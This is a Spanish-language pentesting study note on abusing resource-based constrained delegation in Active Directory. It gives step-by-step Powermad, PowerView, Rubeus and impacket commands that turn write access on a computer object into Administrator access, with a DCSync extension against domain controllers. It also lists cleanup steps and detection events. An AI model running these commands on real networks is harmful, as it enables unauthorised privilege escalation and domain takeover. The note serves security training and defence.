---
tags:
  - Active-Directory
  - Windows
  - Linux
  - Pentesting/Post-Explotacion
Descripción: "RBCD convierte un GenericWrite sobre un equipo en Domain Admin local: creas una cuenta de máquina, la autorizas a delegar y suplantas a Administrator vía S4U"
Fecha de actualización: 2026-11-22
Nota previa: "[[34 - Delegación restringida (constrained)]]"
Nota siguiente: "[[36 - Detección y OPSEC de delegación]]"
Area: "[[AD Delegación de Kerberos.base|Delegación de Kerberos]]"
---
---

<mark style="background: #ADCCFFA6;">La delegación basada en recursos (RBCD) invierte quién decide la delegación: la configura el **recurso de destino**, no el servidor que delega</mark>. El objetivo dice, en su atributo `msDS-AllowedToActOnBehalfOfOtherIdentity`, qué cuentas pueden actuar en su nombre. Eso la vuelve la variante más abusada con diferencia: no hace falta ser Domain Admin para configurarla, basta con poder **escribir ese atributo** sobre un objeto equipo — un permiso (`GenericWrite`, `GenericAll`, `WriteProperty`) mucho más común que los de las otras dos.

# La cadena completa

El ataque canónico convierte <mark style="background: #FFB86CA6;">un `GenericWrite` sobre un equipo en ejecución como `SYSTEM`/`Administrator` en ese equipo</mark>:

```mermaid
flowchart TD
    A[Tienes GenericWrite sobre TARGET$] --> B[1. Creas una cuenta de máquina EVILPC$ que controlas]
    B --> C["2. Escribes en TARGET: 'EVILPC$ puede actuar en mi nombre'<br/>(msDS-AllowedToActOnBehalfOfOtherIdentity)"]
    C --> D["3. Con la clave de EVILPC$: S4U2Self + S4U2Proxy<br/>→ ticket de Administrator hacia TARGET"]
    D --> E[Acceso a TARGET como Administrator]
```

Las tres piezas: una **cuenta de máquina que controlas** (para tener una clave con la que ejecutar S4U), **escribir el atributo** del objetivo (el permiso que ya tienes), y **S4U** (como en la constrained, pero aquí tu cuenta de máquina es la "delegadora").

## Paso 1: crear la cuenta de máquina

Cualquier usuario del dominio puede crear hasta <mark style="background: #FFB8EBA6;">`ms-DS-MachineAccountQuota = 10` cuentas de equipo por defecto</mark>. Esa cuota, pensada para que la gente una sus portátiles al dominio, es la que regala el paso 1.

```powershell
# Windows — Powermad
New-MachineAccount -MachineAccount EVILPC -Password $(ConvertTo-SecureString 'Winter2026!' -AsPlainText -Force)
```

```shell-session
# Linux — impacket
$ impacket-addcomputer -computer-name 'EVILPC$' -computer-pass 'Winter2026!' -dc-ip 172.16.5.5 inlanefreight.local/forend:Klmcargo2
```

## Paso 2: escribir el atributo en el objetivo

```powershell
# Windows — PowerView (resuelve el SD automáticamente)
Set-DomainRBCD -Identity TARGET$ -DelegateFrom EVILPC$
```

```shell-session
# Linux — impacket rbcd.py
$ impacket-rbcd -delegate-from 'EVILPC$' -delegate-to 'TARGET$' -action write -dc-ip 172.16.5.5 inlanefreight.local/forend:Klmcargo2
```

## Paso 3: S4U para suplantar al admin

```powershell
# Windows — Rubeus (deriva el hash de la contraseña y hace S4U completo)
.\Rubeus.exe hash /password:Winter2026! /user:EVILPC$ /domain:inlanefreight.local
.\Rubeus.exe s4u /user:EVILPC$ /rc4:<hash> /impersonateuser:Administrator /msdsspn:cifs/TARGET.inlanefreight.local /ptt
```

```shell-session
# Linux — impacket getST
$ impacket-getST -spn cifs/TARGET.inlanefreight.local -impersonate Administrator -dc-ip 172.16.5.5 'inlanefreight.local/EVILPC$:Winter2026!'
$ KRB5CCNAME=Administrator.ccache impacket-psexec -k -no-pass TARGET.inlanefreight.local
```

<mark style="background: #FF5582A6;">Y como en la constrained, el `/altservice` aplica</mark>: si el objetivo es un DC, pide `cifs/DC01` y reescribe a `ldap/DC01` para DCSync. El truco del *alternate service name* ([[34 - Delegación restringida (constrained)]]) convierte el RBCD sobre un DC en compromiso de dominio.

# Cuándo no hay cuota (y otras vías)

Si `MachineAccountQuota = 0` (hardening recomendado) no puedes crear la cuenta de máquina en el paso 1. Alternativas: usar una cuenta de máquina **que ya controles**, o cualquier cuenta con un SPN (la delegadora no tiene que ser un equipo, solo tener un SPN para que S4U funcione). Un spray o un kerberoasting previos pueden darte esa cuenta.

> [!info]+ El combo con el relay a LDAP (2026)
> RBCD se dispara también **sin** tener `GenericWrite` previo: si puedes **relayar** una autenticación a LDAP (coerción + NTLM relay), escribes tú el `msDS-AllowedToActOnBehalfOfOtherIdentity` sobre el objetivo relayado. `CVE-2026-70229` reabrió el relay a LDAP incluso con *signing*+CBT exigidos (ver [[47 - Vulnerabilidades bleeding-edge]] y [[17 - Detección y evasión de la enumeración LDAP]]) — justamente para escribir este atributo. RBCD es, hoy, el destino favorito del relay a LDAP.

> [!warning]+ Limpieza obligatoria
> Deja el objetivo como estaba: borra el atributo y, si procede, la cuenta de máquina que creaste.
> ```powershell
> Set-DomainObject TARGET$ -Clear 'msds-allowedtoactonbehalfofotheridentity'
> ```
> ```shell-session
> $ impacket-rbcd -delegate-to 'TARGET$' -action remove -delegate-from 'EVILPC$' ...
> ```
> No hacerlo deja una puerta trasera de delegación y evidencia.

> [!warning]+ Detección y OPSEC
> Los indicadores de alta fidelidad: <mark style="background: #FFB86CA6;">`4741` (cuenta de equipo creada)</mark> por un usuario normal —anómalo—, y `5136` (objeto modificado) sobre `msDS-AllowedToActOnBehalfOfOtherIdentity`. Luego el patrón S4U en los `4769`. `Microsoft Defender for Identity` correla la creación de la cuenta con el abuso. Si la cuota es 0, el `4741` desaparece pero el `5136` sigue. Opsec a fondo en [[36 - Detección y OPSEC de delegación]].
>
> Fuentes: [Netwrix — RBCD abuse](https://netwrix.com/en/resources/blog/resource-based-constrained-delegation-abuse/), [Elad Shamir — "Wagging the Dog"](https://shenaniganslabs.io/2019/01/28/Wagging-the-Dog.html), [impacket rbcd.py](https://github.com/fortra/impacket). Permisos de escritura en [[30 - Tácticas de abuso de ACLs]].
